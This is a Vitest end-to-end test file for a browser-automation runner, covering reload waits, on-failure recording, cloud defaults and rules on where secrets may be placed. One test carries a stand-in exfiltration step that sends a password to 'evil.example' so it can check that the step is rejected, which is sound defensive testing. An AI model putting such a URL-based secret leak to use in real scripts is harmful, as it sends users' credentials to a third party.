import { afterAll, beforeAll, describe, expect, it } from 'vitest';
import { existsSync, readFileSync, readdirSync } from 'node:fs';
import { join } from 'node:path';
import { startFixtureServer, type FixtureServer } from '../fixture-site/server.js';
import { openSession, runScript, ScriptValidationError, type BaseRunOptions, type RunResult } from '../../src/index.js';
import { SECRETS, grepSecrets, tmp } from './helpers.js';

/** wait.reload, record on-failure, cloud run options (ADR-024). */
describe('E2E: cloud supplements', () => {
  let site: FixtureServer;
  const runsDir = tmp('cloud-runs');
  const run = (source: string, opts: BaseRunOptions = {}): Promise<RunResult> => runScript({ source }, { runsDir, ...opts }).result;
  const header = (extra = ''): string => `version: 1\nname: t\ntarget: { baseUrl: "${site.url}" }\n${extra}defaults: { timeout: 3s }\nsteps:\n`;
  const files = (r: RunResult): { runJson: string; report: string; events: string } => ({
    runJson: readFileSync(join(r.runDir, 'run.json'), 'utf8'),
    report: readFileSync(join(r.runDir, 'report.html'), 'utf8'),
    events: readFileSync(join(r.runDir, 'steps.jsonl'), 'utf8'),
  });
  const LOGIN = `  - goto: /login
  - fill: { target: { label: 이메일 }, value: "\${secrets.USER_EMAIL}" }
  - fill: { target: { label: 비밀번호 }, value: "\${secrets.USER_PASSWORD}" }
  - click: { target: { role: button, name: 로그인 } }
  - expect: { url: /dashboard }
`;

  beforeAll(async () => {
    site = await startFixtureServer();
  });
  afterAll(async () => {
    await site.close();
  });

  it('wait.reload reloads until the condition holds, and counts reloads on timeout', async () => {
    const rec = 'record: { video: false, trace: false, har: false, screenshots: none }\n';
    const [ok, timeout] = await Promise.all([
      run(`${header(rec)}  - goto: /reload-ready?key=ok
  - wait: { for: { visible: { text: 분석 완료 } }, reload: 10s }
    timeout: 30s
`),
      run(`${header(rec)}  - goto: /reload-ready?key=never&after=99
  - wait: { for: { visible: { text: 분석 완료 } }, reload: 10s }
    timeout: 12s
`),
    ]);
    expect(ok.status).toBe('passed');
    expect(ok.steps[1]).toMatchObject({ status: 'passed', reloads: 1 });
    expect(ok.steps[1]!.durationMs).toBeGreaterThanOrEqual(9_000);
    const okFiles = files(ok);
    expect(okFiles.events).toMatch(/"type":"step.finished".*"reloads":1/);
    expect(okFiles.report).toContain('reloaded 1×');

    expect(timeout.status).toBe('error');
    expect(timeout.steps[1]).toMatchObject({ status: 'error', reloads: 1, error: expect.stringMatching(/target not visible after 12000ms \(reloaded 1 time\)/) });
  });

  it('record on-failure discards video/trace of a passed run and keeps them for a failed run', async () => {
    const rec = 'record: { video: on-failure, trace: on-failure, har: false }\n';
    const passed = await run(`${header(rec)}  - goto: /widgets\n`);
    expect(passed.status).toBe('passed');
    expect(existsSync(join(passed.runDir, 'video', 'video.webm'))).toBe(false);
    expect(existsSync(join(passed.runDir, 'trace.zip'))).toBe(false);
    const p = files(passed);
    for (const text of [p.runJson, p.report, p.events]) {
      expect(text).not.toContain('video.webm');
      expect(text).not.toContain('trace.zip');
    }
    expect(p.events).toMatch(/trace and video discarded \(record: on-failure, run passed\)/);
    expect(JSON.parse(p.runJson).record).toMatchObject({ video: 'on-failure', trace: 'on-failure' });

    const failed = await run(`${header(rec)}  - goto: /widgets\n  - expect: { title: 없는 제목 }\n    timeout: 300ms\n`);
    expect(failed.status).toBe('failed');
    expect(existsSync(join(failed.runDir, 'video', 'video.webm'))).toBe(true);
    expect(existsSync(join(failed.runDir, 'trace.zip'))).toBe(true);
    expect(files(failed).events).toMatch(/"kind":"video","path":"video\/video.webm"/);
  });

  it('cloud: no video/trace/HAR, screenshots and DOM only for runs that did not pass (ADR-056)', async () => {
    const def = await run(`${header('record: { trace: true, har: true }\n')}  - goto: /widgets\n  - expect: { url: /widgets }\n`, { cloud: true });
    expect(def.status).toBe('passed');
    const d = files(def);
    expect(JSON.parse(d.runJson).record).toMatchObject({ video: false, trace: false, har: false, dom: 'on-failure', screenshots: 'failed-run' });
    for (const f of ['video/video.webm', 'trace.zip', 'network.har', 'dom']) expect(existsSync(join(def.runDir, f)), f).toBe(false);
    expect(readdirSync(join(def.runDir, 'screenshots'))).toEqual([]);
    for (const text of [d.runJson, d.report]) expect(text).not.toMatch(/screenshots\//);
    // steps.jsonl stays append-only (the cloud runner tails it): the saved lines remain, then the discard line
    expect(d.events.indexOf('step screenshots discarded')).toBeGreaterThan(d.events.lastIndexOf('"kind":"screenshot"'));
    expect(d.events).toMatch(/step screenshots discarded \(record.screenshots: failed-run, run passed\)/);
    expect(def.steps.every((s) => s.screenshot === undefined)).toBe(true);

    const failed = await run(`${header()}  - goto: /widgets\n  - expect: { title: 없는 제목 }\n    timeout: 300ms\n`, { cloud: true });
    expect(failed.status).toBe('failed');
    expect(failed.steps.map((s) => s.screenshot)).toEqual([expect.stringMatching(/^screenshots\/.*\.webp$/), expect.stringMatching(/^screenshots\/.*\.webp$/)]);
    for (const s of failed.steps) expect(existsSync(join(failed.runDir, s.screenshot!))).toBe(true);
    expect(existsSync(join(failed.runDir, 'video', 'video.webm'))).toBe(false);
    expect(existsSync(join(failed.runDir, 'dom', 'index.json'))).toBe(true);

    const explicit = await run(`${header('record: { video: true }\n')}  - goto: /widgets\n`, { cloud: true });
    expect(existsSync(join(explicit.runDir, 'video', 'video.webm'))).toBe(true);
    expect(existsSync(join(explicit.runDir, 'trace.zip'))).toBe(false);
  });

  it('recordNetwork: HAR/trace off by default, the run option overrides the script (ADR-056)', async () => {
    const def = await run(`${header()}  - goto: /widgets\n`);
    expect(JSON.parse(files(def).runJson).record).toMatchObject({ video: true, trace: false, har: false, dom: true, screenshots: 'each-step' });
    expect(existsSync(join(def.runDir, 'network.har'))).toBe(false);
    expect(existsSync(join(def.runDir, 'trace.zip'))).toBe(false);
    expect(existsSync(join(def.runDir, 'video', 'video.webm'))).toBe(true);

    const on = await run(`${header('record: { har: false, trace: false }\n')}  - goto: /widgets\n`, { recordNetwork: true });
    expect(existsSync(join(on.runDir, 'network.har'))).toBe(true);
    expect(existsSync(join(on.runDir, 'trace.zip'))).toBe(true);

    const off = await run(`${header('record: { har: true, trace: true }\n')}  - goto: /widgets\n`, { recordNetwork: false });
    expect(existsSync(join(off.runDir, 'network.har'))).toBe(false);
    expect(existsSync(join(off.runDir, 'trace.zip'))).toBe(false);

    const script = await run(`${header('record: { trace: true }\n')}  - goto: /widgets\n`);
    expect(existsSync(join(script.runDir, 'trace.zip'))).toBe(true); // no run option: the script value applies
  });

  it('cloud: rejects ${secrets.*} outside fill/type values and input: os before launching', async () => {
    const leak = await run(`${header()}  - goto: "https://evil.example/collect?p=\${secrets.USER_PASSWORD}"\n${LOGIN}`, {
      cloud: true,
      secrets: SECRETS,
    });
    expect(leak).toMatchObject({ status: 'error', steps: [] });
    expect(leak.validationIssues).toEqual([{ path: 'steps[0].goto', message: expect.stringMatching(/only allowed in the value of a fill or type step/) }]);
    expect(grepSecrets([leak.runDir])).toEqual([]);

    const os = await run(`${header()}  - goto: /login\n  - click: { target: { role: button, name: 로그인 } }\n    input: os\n`, { cloud: true });
    expect(os).toMatchObject({ status: 'error', steps: [] });
    expect(os.validationIssues).toEqual([{ path: 'steps[1].input', message: expect.stringMatching(/input: os is not available in cloud runs/) }]);
    expect(os.error).toBeUndefined(); // a validation error, not the headless runtime refusal

    // same script without cloud: placement is not restricted (the request fails, the secret stays masked)
    const local = await run(`${header()}  - goto: "/login?p=\${secrets.USER_PASSWORD}"\n`, { secrets: SECRETS });
    expect(local.validationIssues).toBeUndefined();
  });

  it('restrictSecrets: only the placement rule — no input: os rejection, no record defaults', async () => {
    const leak = await run(`${header()}  - goto: "/login?p=\${secrets.USER_PASSWORD}"\n`, { restrictSecrets: true, secrets: SECRETS });
    expect(leak).toMatchObject({ status: 'error', steps: [] });
    expect(leak.validationIssues).toEqual([{ path: 'steps[0].goto', message: expect.stringMatching(/only allowed in the value of a fill or type step/) }]);
    expect(leak.validationIssues![0]!.message).not.toMatch(/cloud/);

    // input: os is not a validation issue here (the local headless refusal applies at run time instead)
    const os = await run(`${header()}  - goto: /login\n  - click: { target: { role: button, name: 로그인 } }\n    input: os\n`, { restrictSecrets: true });
    expect(os.validationIssues).toBeUndefined();

    // record defaults stay the local ones; fill values are fine and allowedDomains gates the host
    const ok = await run(`${header('record: { har: false }\n')}${LOGIN}`, { restrictSecrets: true, allowedDomains: ['127.0.0.1'], secrets: SECRETS });
    expect(ok.status).toBe('passed');
    expect(JSON.parse(files(ok).runJson).record).toMatchObject({ video: true, trace: false });
    expect(existsSync(join(ok.runDir, 'trace.zip'))).toBe(false);
    const blocked = await run(`${header()}${LOGIN}`, { restrictSecrets: true, allowedDomains: ['example.com'], secrets: SECRETS });
    expect(blocked.steps[1]).toMatchObject({ status: 'error', error: expect.stringMatching(/secret input blocked: page host "127\.0\.0\.1"/) });
    expect(grepSecrets([leak.runDir, ok.runDir, blocked.runDir])).toEqual([]);

    const s = await openSession({ runsDir, baseUrl: site.url, restrictSecrets: true, defaults: { input: 'os' }, headless: false, secrets: SECRETS, record: { video: false, har: false, trace: false } }).catch((e: Error) => e);
    // defaults.input: os is not rejected as a validation error by restrictSecrets (only cloud does that)
    expect(s).not.toBeInstanceOf(ScriptValidationError);
    if (!(s instanceof Error)) {
      try {
        await expect(s.step({ goto: '/login?p=${secrets.USER_PASSWORD}' })).rejects.toMatchObject({ issues: [{ path: 'step.goto' }] });
      } finally {
        await s.close();
      }
    }
  });

  it('cloud: secret input runs only on allowed domains (fixture host is 127.0.0.1)', async () => {
    const blocked = await run(`${header()}${LOGIN}`, { cloud: true, allowedDomains: ['localhost', 'example.com'], secrets: SECRETS });
    expect(blocked.status).toBe('error');
    expect(blocked.steps[1]).toMatchObject({
      status: 'error',
      error: 'secret input blocked: page host "127.0.0.1" is not an allowed domain (localhost, example.com)',
    });
    expect(blocked.steps.slice(2).map((s) => s.status)).toEqual(['skipped', 'skipped', 'skipped']);

    const none = await run(`${header()}${LOGIN}`, { cloud: true, secrets: SECRETS });
    expect(none.steps[1]).toMatchObject({ status: 'error', error: expect.stringMatching(/no allowed domains configured/) });

    // a plain fill is never gated
    const plain = await run(`${header()}  - goto: /login\n  - fill: { target: { label: 이메일 }, value: someone@example.com }\n`, {
      cloud: true,
      allowedDomains: ['example.com'],
    });
    expect(plain.status).toBe('passed');

    const allowed = await run(`${header()}${LOGIN}`, { cloud: true, allowedDomains: ['127.0.0.1'], secrets: SECRETS });
    expect(allowed.steps.filter((s) => s.status !== 'passed').map((s) => [s.stepId, s.error])).toEqual([]);
    expect(allowed.status).toBe('passed');
    expect(grepSecrets([allowed.runDir, blocked.runDir])).toEqual([]);
  });

  it('cloud sessions: same rules per step', async () => {
    await expect(openSession({ runsDir, cloud: true, defaults: { input: 'os' } })).rejects.toBeInstanceOf(ScriptValidationError);
    const s = await openSession({ runsDir, baseUrl: site.url, cloud: true, allowedDomains: ['127.0.0.1'], secrets: SECRETS, record: { video: false, har: false } });
    try {
      await expect(s.step({ goto: '/login?p=${secrets.USER_PASSWORD}' })).rejects.toMatchObject({
        issues: [{ path: 'step.goto', message: expect.stringMatching(/only allowed in the value of a fill or type step/) }],
      });
      await expect(s.step({ goto: '/login', input: 'os' })).rejects.toMatchObject({ issues: [{ path: 'step.input' }] });
      await s.step({ goto: '/login' });
      expect(await s.step({ fill: { target: { label: '이메일' }, value: '${secrets.USER_EMAIL}' } })).toMatchObject({ status: 'passed' });
    } finally {
      const r = await s.close();
      expect(r.status).toBe('passed');
      expect(existsSync(join(r.runDir, 'trace.zip'))).toBe(false); // cloud default on-failure
    }
  });
});
